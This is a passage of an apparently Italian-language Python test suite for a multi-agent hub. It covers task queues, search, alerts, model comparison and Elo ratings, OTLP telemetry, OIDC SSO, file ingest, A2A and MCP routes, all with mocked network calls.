        embeddings_module.set_embedder(None)

    def test_configure_ollama_uses_the_local_service(self):
        store = mock.Mock()
        store.setting.side_effect = lambda key: {
            "embedding_provider": "ollama",
            "embedding_model": "m",
            "embedding_base": "http://localhost:11434",
            "embedding_key": "",
        }.get(key)
        embeddings_module.configure(store)
        try:
            with mock.patch("ryzhuk_os.embeddings.httpx.post") as post:
                post.return_value = mock.Mock(
                    raise_for_status=lambda: None,
                    json=lambda: {"embeddings": [[0.7, 0.8]]},
                )
                self.assertEqual(embeddings_module.embed("x"), [0.7, 0.8])
        finally:
            embeddings_module.set_embedder(None)


class TestProvidersMore(unittest.TestCase):
    """I servizi OpenAI-compatibili aggiunti: DeepInfra e Fireworks."""

    def test_deepinfra_and_fireworks_have_base_and_models(self):
        self.assertIn("deepinfra", providers.DEFAULT_BASE)
        self.assertIn("fireworks", providers.DEFAULT_BASE)
        self.assertTrue(providers.CATALOG["deepinfra"])
        self.assertTrue(providers.CATALOG["fireworks"])
        self.assertNotIn("deepinfra", providers.LITELLM_PROVIDERS)
        self.assertNotIn("fireworks", providers.LITELLM_PROVIDERS)


# --------------------------------------------------------- coda di compiti


class TestTaskQueue(unittest.TestCase):
    """La coda: quello che resta da fare, e chi lo ha mosso."""

    def setUp(self):
        self.store = _temp_store()

    def test_a_task_without_a_title_is_refused(self):
        with self.assertRaises(ValueError):
            self.store.add_task("   ")

    def test_what_is_happening_now_comes_first_and_what_is_closed_comes_last(self):
        self.store.add_task("uno")
        due = self.store.add_task("due")
        self.store.update_task(due["id"], state="fatta")
        tre = self.store.add_task("tre")
        self.store.update_task(tre["id"], state="in corso")
        quattro = self.store.add_task("quattro")
        self.store.update_task(quattro["id"], state="bloccata")
        titles = [t["title"] for t in self.store.tasks()]
        self.assertEqual(titles, ["tre", "uno", "quattro", "due"])

    def test_an_unknown_state_does_not_overwrite_a_good_one(self):
        task = self.store.add_task("uno")
        self.store.update_task(task["id"], state="inventato")
        self.assertEqual(self.store.task(task["id"])["state"], "da fare")

    def test_changing_a_task_moves_its_clock_forward(self):
        task = self.store.add_task("uno")
        time.sleep(0.01)
        after = self.store.update_task(task["id"], state="in corso")
        self.assertGreater(after["updatedAt"], task["updatedAt"])

    def test_only_the_finished_ones_are_cleared(self):
        self.store.add_task("resta")
        done = self.store.add_task("finita")
        self.store.update_task(done["id"], state="fatta")
        self.assertEqual(self.store.clear_done_tasks(), 1)
        self.assertEqual([t["title"] for t in self.store.tasks()], ["resta"])


class TestTaskProtocol(unittest.TestCase):
    """Il blocco recintato con cui un agente muove la coda."""

    def setUp(self):
        self.store = _temp_store()
        self.agent = self.store.add_agent(name="Capo")

    def test_a_malformed_line_is_skipped_not_fatal(self):
        found = task_queue.parse('```compito\n{non json}\n{"nuovo": "vero"}\n```')
        self.assertEqual(found, [{"nuovo": "vero"}])

    def test_no_more_than_the_ceiling_is_taken(self):
        lines = "\n".join('{"nuovo": "c%d"}' % n for n in range(30))
        self.assertEqual(
            len(task_queue.parse("```compito\n" + lines + "\n```")), task_queue.MAX_OPS
        )

    def test_opening_a_task_records_who_opened_it(self):
        task_queue.apply(self.store, self.agent, [{"nuovo": "montare il ponteggio"}])
        task = self.store.tasks()[0]
        self.assertEqual(task["title"], "montare il ponteggio")
        self.assertEqual(task["author"], "Capo")
        self.assertTrue([r for r in self.store.audit(20) if r["kind"] == "compito"])

    def test_a_task_is_named_by_title_as_well_as_by_id(self):
        self.store.add_task("posare i cavi")
        lines = task_queue.apply(self.store, self.agent, [{"fatta": "posare i cavi"}])
        self.assertEqual(self.store.tasks()[0]["state"], "fatta")
        self.assertIn("[compito fatta]", lines[0])

    def test_taking_a_task_in_hand_puts_a_name_on_it(self):
        self.store.add_task("intonacare")
        task_queue.apply(self.store, self.agent, [{"stato": "intonacare", "a": "in corso"}])
        task = self.store.tasks()[0]
        self.assertEqual((task["state"], task["ownerName"]), ("in corso", "Capo"))

    def test_blocking_a_task_writes_down_why(self):
        self.store.add_task("gettare il solaio")
        task_queue.apply(
            self.store,
            self.agent,
            [{"bloccata": "gettare il solaio", "perche": "manca il cemento"}],
        )
        task = self.store.tasks()[0]
        self.assertEqual(task["state"], "bloccata")
        self.assertIn("manca il cemento", task["detail"])

    def test_a_task_that_does_not_exist_is_reported_not_invented(self):
        lines = task_queue.apply(self.store, self.agent, [{"fatta": "mai vista"}])
        self.assertIn("[compito non trovato]", lines[0])
        self.assertEqual(self.store.tasks(), [])


class TestTaskQueueLive(HubCase):
    """Chi guarda la pagina deve vedere il movimento nello stesso istante."""

    def test_an_agent_moves_the_queue_from_inside_its_reply(self):
        reply = (
            "Comincio.\n\n```compito\n"
            '{"nuovo": "scrivere il rapporto", "dettaglio": "due pagine"}\n```'
        )
        self.install(FakeProvider(reply=lambda agent, messages: reply))
        agent = self.store.add_agent(name="Dora")
        thread = "agent:" + agent["id"]
        self.hub.say_to_agent(agent["id"], "apri un compito")
        self.assertTrue(_wait_for(lambda: len(self.store.messages(thread)) == 2))
        self.assertTrue(_wait_for(lambda: len(self.store.tasks()) == 1))
        task = self.store.tasks()[0]
        self.assertEqual(task["title"], "scrivere il rapporto")
        self.assertEqual(task["author"], "Dora")
        self.assertTrue(_wait_for(lambda: any(e["kind"] == "tasks" for e in self.events)))

    def test_an_agent_with_the_power_off_leaves_the_queue_alone(self):
        reply = '```compito\n{"nuovo": "non deve comparire"}\n```'
        self.install(FakeProvider(reply=lambda agent, messages: reply))
        self.store.set_setting("cap.compiti", permissions.OFF)
        agent = self.store.add_agent(name="Muta")
        thread = "agent:" + agent["id"]
        self.hub.say_to_agent(agent["id"], "apri un compito")
        self.assertTrue(_wait_for(lambda: len(self.store.messages(thread)) == 2))
        self.assertEqual(self.store.tasks(), [])


class TestTaskApi(ServerCase):
    """La coda vista da fuori: aggiunta, avanzamento, pulizia."""

    def test_the_queue_travels_with_the_first_snapshot(self):
        status, body = self.call("GET", "/api/state")
        self.assertEqual(status, 200)
        self.assertIn("tasks", body)

    def test_a_task_can_be_opened_advanced_and_cleared(self):
        status, body = self.call("POST", "/api/tasks", {"title": "controllare i giunti"})
        self.assertEqual(status, 200)
        task_id = body["task"]["id"]
        self.assertEqual(body["task"]["state"], "da fare")

        status, body = self.call("PATCH", "/api/tasks/" + task_id, {"state": "fatta"})
        self.assertEqual(body["task"]["state"], "fatta")

        status, body = self.call("POST", "/api/tasks/clear", {})
        self.assertGreaterEqual(body["removed"], 1)
        _, listing = self.call("GET", "/api/tasks")
        self.assertNotIn(task_id, [t["id"] for t in listing["tasks"]])

    def test_a_task_without_a_title_is_refused_with_a_reason(self):
        status, body = self.call("POST", "/api/tasks", {"title": "  "})
        self.assertEqual(status, 400)
        self.assertIn("titolo", body["error"])

    def test_an_unknown_task_is_a_clean_404(self):
        status, _ = self.call("PATCH", "/api/tasks/" + "a" * 12, {"state": "fatta"})
        self.assertEqual(status, 404)


# --------------------------------------------------- ricerca e avvisi


class TestSearch(unittest.TestCase):
    """Ritrovare una frase detta settimane fa, senza scorrere."""

    def setUp(self):
        self.store = _temp_store()
        self.store.add_message("agent:aaa", "user", "io", "la chiave di deepseek e' scaduta")
        self.store.add_message("agent:aaa", "agent", "Dora", "ho rifatto la chiave, ora risponde")
        self.store.add_message("room:bbb", "user", "io", "parliamo del preventivo")

    def test_all_the_words_must_be_there_not_just_one(self):
        both = self.store.search_messages("chiave scaduta")
        self.assertEqual(len(both), 1)
        self.assertIn("scaduta", both[0]["snippet"])
        self.assertEqual(len(self.store.search_messages("chiave")), 2)

    def test_an_empty_question_gets_an_empty_answer_not_everything(self):
        self.assertEqual(self.store.search_messages("   "), [])
        self.assertEqual(self.store.search_messages("a"), [])

    def test_the_search_can_be_kept_to_one_thread(self):
        self.assertEqual(len(self.store.search_messages("preventivo")), 1)
        self.assertEqual(self.store.search_messages("preventivo", thread="agent:aaa"), [])

    def test_the_newest_comes_first(self):
        found = self.store.search_messages("chiave")
        self.assertGreaterEqual(found[0]["at"], found[1]["at"])


class TestAlerts(unittest.TestCase):
    """Pochi avvisi, e mai uno che blocchi il lavoro."""

    def setUp(self):
        alert_module.clear()
        self.seen: list[dict] = []

    def test_an_alert_reaches_the_page_and_the_history(self):
        alert_module.notify(self.seen.append, "missione", "finita", "info")
        self.assertEqual(self.seen[0]["tipo"], "missione")
        self.assertEqual(len(alert_module.recent()), 1)

    def test_a_broken_page_does_not_break_the_alert(self):
        def rotto(_event):
            raise RuntimeError("la pagina non c'e' piu'")

        alert_module.notify(rotto, "spesa", "vicino al tetto", "attenzione")
        self.assertEqual(len(alert_module.recent()), 1)

    def test_the_history_does_not_grow_without_end(self):
        for n in range(alert_module.STORICO + 20):
            alert_module.notify(self.seen.append, "test", str(n))
        self.assertEqual(len(alert_module.recent()), alert_module.STORICO)

    def test_the_budget_warns_once_per_step_and_before_the_wall(self):
        budget = alert_module.Budget()
        self.assertIsNone(budget.check(self.seen.append, 4.0, 10.0))
        first = budget.check(self.seen.append, 8.5, 10.0)
        self.assertEqual(first["livello"], "attenzione")
        self.assertIsNone(budget.check(self.seen.append, 9.0, 10.0))
        second = budget.check(self.seen.append, 10.5, 10.0)
        self.assertEqual(second["livello"], "grave")
        self.assertIsNone(budget.check(self.seen.append, 12.0, 10.0))

    def test_without_a_ceiling_nobody_is_warned(self):
        budget = alert_module.Budget()
        self.assertIsNone(budget.check(self.seen.append, 900.0, 0))
        self.assertEqual(self.seen, [])


class TestSearchApi(ServerCase):
    def test_the_search_answers_over_http(self):
        status, body = self.call("GET", "/api/search?q=")
        self.assertEqual(status, 200)
        self.assertEqual(body["results"], [])

    def test_the_alerts_can_be_read_and_emptied(self):
        alert_module.notify(lambda _e: None, "test", "una prova")
        status, body = self.call("GET", "/api/alerts")
        self.assertEqual(status, 200)
        self.assertTrue(body["alerts"])
        self.call("POST", "/api/alerts/clear", {})
        _, after = self.call("GET", "/api/alerts")
        self.assertEqual(after["alerts"], [])


# ------------------------------------------------------ confronto affiancato


class TestComparison(HubCase):
    """La stessa domanda a piu' modelli, e la scelta che ne resta."""

    def _two(self):
        uno = self.store.add_agent(
            name="Uno", kind="api", provider="deepseek", model="deepseek-chat"
        )
        due = self.store.add_agent(
            name="Due", kind="api", provider="anthropic", model="claude-sonnet-5"
        )
        return uno, due

    def test_one_agent_alone_is_not_a_comparison(self):
        uno, _ = self._two()
        self.assertIn("error", self.hub.compare("che ne pensi?", [uno["id"]]))

    def test_an_empty_question_is_refused(self):
        uno, due = self._two()
        self.assertIn("error", self.hub.compare("  ", [uno["id"], due["id"]]))

    def test_both_answer_on_the_same_thread(self):
        self.install(FakeProvider())
        uno, due = self._two()
        out = self.hub.compare("come si fa?", [uno["id"], due["id"]])
        thread = out["thread"]
        self.assertTrue(
            _wait_for(
                lambda: len([m for m in self.store.messages(thread) if m["role"] == "agent"]) == 2
            )
        )
        authors = sorted(m["author"] for m in self.store.messages(thread) if m["role"] == "agent")
        self.assertEqual(authors, ["Due", "Uno"])

    def test_the_choice_is_recorded_with_the_name_of_the_winner(self):
        self.install(FakeProvider())
        uno, due = self._two()
        out = self.hub.compare("come si fa?", [uno["id"], due["id"]])
        decided = self.store.decide_comparison(out["comparisonId"], due["id"], "piu' preciso")
        self.assertEqual(decided["winnerName"], "Due")
        self.assertEqual(decided["why"], "piu' preciso")

    def test_a_decided_comparison_becomes_a_training_pair(self):
        self.install(FakeProvider())
        uno, due = self._two()
        out = self.hub.compare("come si fa?", [uno["id"], due["id"]])
        thread = out["thread"]
        self.assertTrue(
            _wait_for(
                lambda: len([m for m in self.store.messages(thread) if m["role"] == "agent"]) == 2
            )
        )
        self.store.decide_comparison(out["comparisonId"], due["id"])
        pairs = [
            row
            for row in datasets.preferences(self.store)
            if row["meta"].get("fonte") == "confronti"
        ]
        self.assertEqual(len(pairs), 1)
        self.assertIn("[Due]", pairs[0]["scelto"])
        self.assertIn("[Uno]", pairs[0]["scartato"])

    def test_an_undecided_comparison_teaches_nothing(self):
        self.install(FakeProvider())
        uno, due = self._two()
        out = self.hub.compare("come si fa?", [uno["id"], due["id"]])
        self.assertTrue(
            _wait_for(
                lambda: (
                    len([m for m in self.store.messages(out["thread"]) if m["role"] == "agent"])
                    == 2
                )
            )
        )
        self.assertEqual(
            [
                row
                for row in datasets.preferences(self.store)
                if row["meta"].get("fonte") == "confronti"
            ],
            [],
        )


# ------------------------------------------------------------- arena
class TestArena(unittest.TestCase):
    """La classifica Elo che nasce dalle preferenze dichiarate."""

    def setUp(self):
        self.store = _temp_store()

    def _agent(self, name):
        return self.store.add_agent(name=name, kind="api", provider="p", model=name)

    def test_expected_is_symmetric(self):
        self.assertAlmostEqual(arena.expected(1600, 1400) + arena.expected(1400, 1600), 1.0)

    def test_a_win_moves_points_without_creating_them(self):
        a, b = arena.duel(1500, 1500, True)
        self.assertAlmostEqual(a + b, 3000.0)
        self.assertGreater(a, b)

    def test_an_upset_moves_more_than_a_sure_win(self):
        # Il favorito che batte lo sfavorito: variazione piccola.
        winner, _ = arena.duel(1600, 1400, True)
        # Lo sfavorito che batte il favorito: sorpresa, variazione grande.
        upset, _ = arena.duel(1400, 1600, True)
        self.assertGreater(abs(upset - 1400), abs(winner - 1600))

    def test_deciding_a_comparison_updates_the_rating(self):
        uno = self._agent("Uno")
        due = self._agent("Due")
        comparison = self.store.add_comparison("come si fa?", [uno["id"], due["id"]])
        self.store.decide_comparison(comparison["id"], due["id"])
        rows = {r["name"]: r for r in self.store.ratings()}
        self.assertGreater(rows["Due"]["rating"], rows["Uno"]["rating"])
        self.assertEqual(rows["Due"]["wins"], 1)
        self.assertEqual(rows["Uno"]["losses"], 1)

    def test_a_three_way_comparison_rewards_the_winner_against_all(self):
        uno = self._agent("Uno")
        due = self._agent("Due")
        tre = self._agent("Tre")
        comparison = self.store.add_comparison("x", [uno["id"], due["id"], tre["id"]])
        self.store.decide_comparison(comparison["id"], tre["id"])
        rows = {r["name"]: r for r in self.store.ratings()}
        self.assertEqual(rows["Tre"]["wins"], 2)
        self.assertEqual(rows["Uno"]["losses"], 1)
        self.assertEqual(rows["Due"]["losses"], 1)
        self.assertGreater(rows["Tre"]["rating"], rows["Uno"]["rating"])

    def test_the_leaderboard_is_sorted_by_rating(self):
        a = self._agent("A")
        b = self._agent("B")
        c = self._agent("C")
        self.store.decide_comparison(
            self.store.add_comparison("x", [a["id"], b["id"]])["id"], a["id"]
        )
        self.store.decide_comparison(
            self.store.add_comparison("x", [a["id"], c["id"]])["id"], a["id"]
        )
        ratings = [r["rating"] for r in self.store.ratings()]
        self.assertEqual(ratings, sorted(ratings, reverse=True))

    def test_deciding_a_comparison_updates_model_ratings(self):
        uno = self.store.add_agent(name="Uno", kind="api", provider="p", model="m1")
        due = self.store.add_agent(name="Due", kind="api", provider="q", model="m2")
        comparison = self.store.add_comparison("x", [uno["id"], due["id"]])
        self.store.decide_comparison(comparison["id"], due["id"])
        models = {r["name"]: r for r in self.store.ratings("model")}
        self.assertIn("m2", models)
        self.assertIn("m1", models)
        self.assertGreater(models["m2"]["rating"], models["m1"]["rating"])

    def test_same_model_does_not_fight_itself(self):
        uno = self.store.add_agent(name="Uno", kind="api", provider="p", model="m")
        due = self.store.add_agent(name="Due", kind="api", provider="p", model="m")
        comparison = self.store.add_comparison("x", [uno["id"], due["id"]])
        self.store.decide_comparison(comparison["id"], due["id"])
        self.assertEqual(self.store.ratings("model"), [])
        self.assertEqual(len(self.store.ratings("agent")), 2)

    def test_model_ratings_are_sorted(self):
        a = self.store.add_agent(name="A", kind="api", provider="p", model="ma")
        b = self.store.add_agent(name="B", kind="api", provider="p", model="mb")
        self.store.decide_comparison(
            self.store.add_comparison("x", [a["id"], b["id"]])["id"], a["id"]
        )
        ratings = [r["rating"] for r in self.store.ratings("model")]
        self.assertEqual(ratings, sorted(ratings, reverse=True))

    def test_an_unknown_winner_does_not_touch_the_arena(self):
        uno = self._agent("Uno")
        due = self._agent("Due")
        comparison = self.store.add_comparison("x", [uno["id"], due["id"]])
        self.store.decide_comparison(comparison["id"], "ffffffffffff")
        self.assertEqual(self.store.ratings(), [])


class TestArenaHttp(ServerCase):
    """La rotta dell'arena accetta anche la classifica per modello."""

    def test_the_arena_route_accepts_model_kind(self):
        self.server_module.STORE.add_agent(name="Uno", kind="api", provider="p", model="m1")
        self.server_module.STORE.add_agent(name="Due", kind="api", provider="q", model="m2")
        status, body = self.call("GET", "/api/arena?kind=model")
        self.assertEqual(status, 200)
        self.assertEqual(body.get("kind"), "model")
        self.assertIn("ratings", body)


# ---------------------------------------------------------- telemetria
class TestTelemetry(unittest.TestCase):
    """Le tracce tradotte nel formato OTLP delle semantic GenAI."""

    def setUp(self):
        self.store = _temp_store()

    def test_a_model_span_maps_to_gen_ai_attributes(self):
        self.store.add_span(
            trace_id="a1b2c3d4e5f6",
            span_id="a1b2c3d4e5f6",
            kind="traccia",
            name="Dora",
            agent={"id": "x", "name": "Dora"},
        )
        self.store.add_span(
            trace_id="a1b2c3d4e5f6",
            parent_id="a1b2c3d4e5f6",
            kind="modello",
            name="Dora",
            model="claude-sonnet-5",
            tokens_in=10,
            tokens_out=5,
            cost_usd=0.01,
            ms=200,
        )
        payload = telemetry.build_otlp(self.store)
        spans = payload["resourceSpans"][0]["scopeSpans"][0]["spans"]
        self.assertEqual(len(spans), 2)
        attrs = {a["key"]: a["value"] for a in spans[1]["attributes"]}
        self.assertEqual(attrs["gen_ai.operation.name"]["stringValue"], "chat")
        self.assertEqual(attrs["gen_ai.request.model"]["stringValue"], "claude-sonnet-5")
        self.assertEqual(attrs["gen_ai.usage.input_tokens"]["intValue"], "10")
        self.assertEqual(attrs["gen_ai.usage.output_tokens"]["intValue"], "5")
        self.assertEqual(attrs["gen_ai.usage.cost"]["doubleValue"], 0.01)
        self.assertEqual(spans[1]["status"]["code"], 1)

    def test_trace_ids_are_padded_to_otlp_lengths(self):
        span = {
            "id": "abc123",
            "traceId": "abc123",
            "parentId": "",
            "at": 1000.0,
            "ms": 0,
            "kind": "modello",
            "name": "",
            "model": "",
            "tokensIn": 0,
            "tokensOut": 0,
            "costUsd": 0,
            "error": "",
        }
        out = telemetry.span_to_otlp(span)
        self.assertEqual(len(out["traceId"]), 32)
        self.assertEqual(len(out["spanId"]), 16)
        self.assertNotIn("parentSpanId", out)

    def test_an_error_becomes_an_error_status(self):
        span = self.store.add_span(
            trace_id="t",
            span_id="t",
            kind="modello",
            name="Dora",
            error="chiave rifiutata",
        )
        out = telemetry.span_to_otlp(span)
        self.assertEqual(out["status"]["code"], 2)
        attrs = {a["key"]: a["value"] for a in out["attributes"]}
        self.assertEqual(attrs["gen_ai.response.error"]["stringValue"], "chiave rifiutata")

    def test_export_posts_to_the_collector(self):
        self.store.add_span(trace_id="t", span_id="t", kind="traccia", name="Dora")
        with mock.patch("ryzhuk_os.telemetry.httpx.post") as post:
            post.return_value = mock.Mock(status_code=200, raise_for_status=lambda: None)
            result = telemetry.export(self.store, "http://localhost:4318", 10)
        self.assertEqual(result["sent"], 1)
        self.assertEqual(post.call_args.args[0], "http://localhost:4318/v1/traces")


# ------------------------------------------------------------- SSO (OIDC)
class TestSso(unittest.TestCase):
    """Le funzioni pure del flusso OIDC, senza rete."""

    def _token(self, claims, secret="segretissimo"):
        def b64(d):
            return base64.urlsafe_b64encode(d).rstrip(b"=").decode()

        header = b64(json.dumps({"alg": "HS256"}).encode())
        payload = b64(json.dumps(claims).encode())
        signing = (header + "." + payload).encode()
        sig = b64(hmac.new(secret.encode(), signing, hashlib.sha256).digest())
        return header + "." + payload + "." + sig

    def test_verify_accepts_a_valid_token(self):
        tok = self._token(
            {
                "iss": "https://iss",
                "aud": "client1",
                "sub": "123",
                "nonce": "n",
                "exp": time.time() + 60,
            }
        )
        self.assertEqual(
            sso.verify_id_token(tok, "client1", "https://iss", "n", secret="segretissimo")["sub"],
            "123",
        )

    def test_verify_rejects_a_wrong_nonce(self):
        tok = self._token(
            {
                "iss": "https://iss",
                "aud": "client1",
                "sub": "123",
                "nonce": "n",
                "exp": time.time() + 60,
            }
        )
        with self.assertRaises(ValueError):
            sso.verify_id_token(tok, "client1", "https://iss", "altra", secret="segretissimo")

    def test_verify_rejects_an_expired_token(self):
        tok = self._token(
            {
                "iss": "https://iss",
                "aud": "client1",
                "sub": "123",
                "exp": time.time() - 10,
            }
        )
        with self.assertRaises(ValueError):
            sso.verify_id_token(tok, "client1", "https://iss", secret="segretissimo")

    def test_username_prefers_preferred_username_then_email_then_sub(self):
        self.assertEqual(
            sso.username_from_claims({"preferred_username": "a", "email": "b", "sub": "c"}),
            "a",
        )
        self.assertEqual(sso.username_from_claims({"email": "b", "sub": "c"}), "b")
        self.assertEqual(sso.username_from_claims({"sub": "c"}), "c")
        self.assertEqual(sso.username_from_claims({}), "")

    def test_authorization_url_carries_the_right_parameters(self):
        url = sso.authorization_url(
            {"authorization_endpoint": "https://iss/auth"},
            "client1",
            "http://localhost:8801/api/sso/callback",
            "stato",
            "nonce",
        )
        self.assertIn("response_type=code", url)
        self.assertIn("client_id=client1", url)
        self.assertIn("state=stato", url)
        self.assertIn("nonce=nonce", url)


class TestSsoHttp(ServerCase):
    """Le rotte SSO, con un provider finto e un id_token HS256."""

    def test_status_is_reachable_without_a_token(self):
        status, body = self.call("GET", "/api/sso/status", token=False)
        self.assertEqual(status, 200)
        self.assertIn("configured", body)

    def test_authorize_without_config_is_refused(self):
        status, body = self.call("GET", "/api/sso/authorize", token=False)
        self.assertEqual(status, 400)

    def test_callback_completes_login_with_a_mocked_provider(self):
        secret = "segretissimo"

        def b64(d):
            return base64.urlsafe_b64encode(d).rstrip(b"=").decode()

        def make_token(claims):
            header = b64(json.dumps({"alg": "HS256"}).encode())
            payload = b64(json.dumps(claims).encode())
            sig = b64(
                hmac.new(
                    secret.encode(), (header + "." + payload).encode(), hashlib.sha256
                ).digest()
            )
            return header + "." + payload + "." + sig

        config = {
            "authorization_endpoint": "https://iss/auth",
            "token_endpoint": "https://iss/token",
        }
        sm = self.server_module
        nonce_holder = {}

        def fake_exchange(*_args, **_kwargs):
            claims = {
                "iss": "https://iss",
                "aud": "client1",
                "sub": "u1",
                "email": "sso@example.com",
                "nonce": nonce_holder["nonce"],
                "exp": time.time() + 60,
            }
            return {"id_token": make_token(claims)}

        with (
            mock.patch.object(
                sm.sso,
                "configured",
                return_value={
                    "issuer": "https://iss",
                    "clientId": "client1",
                    "clientSecret": secret,
                },
            ),
            mock.patch.object(sm.sso, "discover", return_value=config),
            mock.patch.object(sm.sso, "exchange", side_effect=fake_exchange),
        ):
            status, authz = self.call("GET", "/api/sso/authorize", token=False)
            self.assertEqual(status, 200)
            state = authz["state"]
            nonce_holder["nonce"] = sm.SSO_STATES[state]["nonce"]
            status, body = self.call(
                "GET", f"/api/sso/callback?code=xx&state={state}&json=1", token=False
            )
            self.assertEqual(status, 200)
            self.assertTrue(body.get("token"))
            self.assertEqual(body["user"]["username"], "sso@example.com")


# ------------------------------------------------------------ parser file
class TestParsers(unittest.TestCase):
    """Estrarre testo da un file, senza dipendere dalle librerie opzionali."""

    def test_a_text_file_is_read(self):
        path = Path(tempfile.mkdtemp()) / "nota.txt"
        path.write_text("prima riga\nseconda riga", encoding="utf-8")
        self.assertEqual(parsers.parse_file(path), "prima riga\nseconda riga")

    def test_an_unknown_extension_falls_back_to_text(self):
        path = Path(tempfile.mkdtemp()) / "nota.sconosciuta"
        path.write_text("contenuto di prova", encoding="utf-8")
        self.assertEqual(parsers.parse_file(path), "contenuto di prova")

    def test_a_missing_file_raises(self):
        with self.assertRaises(FileNotFoundError):
            parsers.parse_file(Path(tempfile.mkdtemp()) / "non_esiste.txt")

    def test_capabilities_reports_what_is_installed(self):
        caps = parsers.capabilities()
        for key in ("pdf", "docx", "ocr"):
            self.assertIsInstance(caps[key], bool)

    def test_strip_html_leaves_the_readable_text(self):
        html = (
            "<html><head><style>a{color:red}</style></head><body>"
            "<h1>Titolo</h1><p>Ciao &amp; arrivederci</p></body></html>"
        )
        text = parsers.strip_html(html)
        self.assertIn("Titolo", text)
        self.assertIn("Ciao & arrivederci", text)
        self.assertNotIn("<h1>", text)
        self.assertNotIn("color:red", text)


class TestKnowledgeImportHttp(ServerCase):
    """L'import di un file nella conoscenza, da un browser vero."""

    def test_importing_a_text_file_creates_a_document(self):
        path = Path(tempfile.mkdtemp()) / "verbale.txt"
        path.write_text("il server ascolta sulla porta 8801", encoding="utf-8")
        status, body = self.call("POST", "/api/knowledge/import", {"path": str(path)})
        self.assertEqual(status, 200)
        self.assertGreater(body["document"]["chunks"], 0)

    def test_importing_a_missing_file_is_a_404(self):
        status, body = self.call(
            "POST",
            "/api/knowledge/import",
            {"path": "/non/esiste/da/nessuna/parte.txt"},
        )
        self.assertEqual(status, 404)


class TestKnowledgeIngestHttp(ServerCase):
    """L'ingest da URL, da un browser vero (rete simulata)."""

    def test_ingesting_a_url_creates_a_document(self):
        with mock.patch(
            "ryzhuk_os.parsers.fetch_text",
            return_value="la guida parla della porta 8801",
        ):
            status, body = self.call(
                "POST", "/api/knowledge/ingest", {"url": "https://esempio.it/guida"}
            )
        self.assertEqual(status, 200)
        self.assertEqual(len(body["documents"]), 1)
        self.assertEqual(body["documents"][0]["url"], "https://esempio.it/guida")

    def test_a_broken_url_is_reported_not_fatal(self):
        def fail(_url):
            raise RuntimeError("non raggiungibile")

        with mock.patch("ryzhuk_os.parsers.fetch_text", side_effect=fail):
            status, body = self.call(
                "POST", "/api/knowledge/ingest", {"url": "https://esempio.it/rotto"}
            )
        self.assertEqual(status, 200)
        self.assertEqual(len(body["documents"]), 0)
        self.assertEqual(len(body["errors"]), 1)

    def test_without_a_url_it_is_a_400(self):
        status, body = self.call("POST", "/api/knowledge/ingest", {})
        self.assertEqual(status, 400)


# ------------------------------------------------------------- A2A (agenti)
class TestA2a(unittest.TestCase):
    """Le funzioni pure di Agent2Agent, senza rete."""

    def test_a_card_describes_the_agent(self):
        card = a2a.agent_card(
            {"name": "Dora", "role": "rivede il codice", "capabilities": ["shell"]},
            "http://localhost:8801",
        )
        self.assertEqual(card["name"], "Dora")
        self.assertTrue(card["url"].endswith("/api/a2a/rpc"))
        self.assertEqual(card["skills"][0]["id"], "shell")

    def test_text_of_message_joins_parts(self):
        msg = {
            "parts": [
                {"kind": "text", "text": "ciao"},
                {"kind": "text", "text": "mondo"},
            ]
        }
        self.assertEqual(a2a.text_of_message(msg), "ciao\nmondo")

    def test_text_from_result_unpacks_the_message(self):
        data = {"result": {"message": {"parts": [{"text": "risposta"}]}}}
        self.assertEqual(a2a.text_from_result(data), "risposta")

    def test_send_message_posts_json_rpc(self):
        with mock.patch("ryzhuk_os.a2a.safe_http.post") as post:
            post.return_value = mock.Mock(
                raise_for_status=lambda: None,
                json=lambda: {"result": {"message": {"parts": [{"text": "ok"}]}}},
            )
            out = a2a.send_message({"url": "http://peer/api/a2a/rpc"}, "salve")
        self.assertEqual(out, "ok")
        payload = post.call_args.kwargs["json"]
        self.assertEqual(payload["method"], "message/send")
        self.assertEqual(payload["params"]["message"]["parts"][0]["text"], "salve")


class TestA2aHttp(ServerCase):
    """Le rotte A2A viste da un browser vero."""

    def test_cards_list_the_local_agents(self):
        self.server_module.STORE.add_agent(name="Dora", kind="api", provider="p", model="m")
        status, body = self.call("GET", "/api/a2a/cards")
        self.assertEqual(status, 200)
        self.assertTrue(any(c["name"] == "Dora" for c in body["agents"]))

    def test_rpc_routes_a_message_to_an_agent(self):
        agent = self.server_module.STORE.add_agent(name="Dora", kind="api", provider="p", model="m")
        sm = self.server_module
        with mock.patch.object(
            sm.HUB,
            "say_to_agent_now",
            return_value={"text": "ciao da Dora", "agentName": "Dora"},
        ):
            status, body = self.call(
                "POST",
                "/api/a2a/rpc",
                {
                    "jsonrpc": "2.0",
                    "id": 1,
                    "method": "message/send",
                    "params": {
                        "agentId": agent["id"],
                        "message": {
                            "role": "user",
                            "parts": [{"kind": "text", "text": "salve"}],
                        },
                    },
                },
            )
        self.assertEqual(status, 200)
        self.assertEqual(body["result"]["message"]["parts"][0]["text"], "ciao da Dora")


# -------------------------------------------------------- MCP (server)


class TestMcp(unittest.TestCase):
    """Le funzioni pure del server MCP, senza rete ne' database."""

    def test_tools_list_names_the_five_tools(self):
        names = [t["name"] for t in mcp_server.tools_list()]
        self.assertEqual(
            names,
            [
                "elenca_agenti",
                "elenca_stanze",
                "invia_a_agente",
                "scrivi_in_stanza",
                "cerca_conversazioni",
            ],
        )

    def test_discover_and_initialize_present_the_server(self):
        result = mcp_server.dispatch(None, None, "server/discover")
        self.assertEqual(result["serverInfo"]["name"], "Ryzhuk OS")
        init = mcp_server.dispatch(None, None, "initialize")
        self.assertIn("tools", init["capabilities"])

    def test_ping_and_tools_list_answer(self):
        self.assertEqual(mcp_server.dispatch(None, None, "ping"), {})
        listed = mcp_server.dispatch(None, None, "tools/list")
        self.assertEqual(len(listed["tools"]), 5)

    def test_an_unknown_method_raises(self):
        with self.assertRaises(mcp_server.McpError):
            mcp_server.dispatch(None, None, "boh")

    def test_an_unknown_tool_raises(self):
        with self.assertRaises(mcp_server.McpError):
            mcp_server.dispatch(None, None, "tools/call", {"name": "boh"})

    def test_elenca_agenti_describes_them(self):
        store = mock.Mock()
        store.agents.return_value = [
            {
                "id": "a",
                "name": "Dora",
                "kind": "api",
                "model": "m",
                "role": "rivede il codice",
                "capabilities": ["shell"],
                "enabled": True,
            }
        ]
        result = mcp_server.call_tool(store, None, "elenca_agenti", {})
        text = result["content"][0]["text"]
        self.assertIn("Dora", text)
        self.assertIn("rivede il codice", text)
        self.assertFalse(result["isError"])

    def test_invia_a_agente_returns_the_reply(self):
        store = mock.Mock()
        store.agent.return_value = {"id": "a", "name": "Dora"}
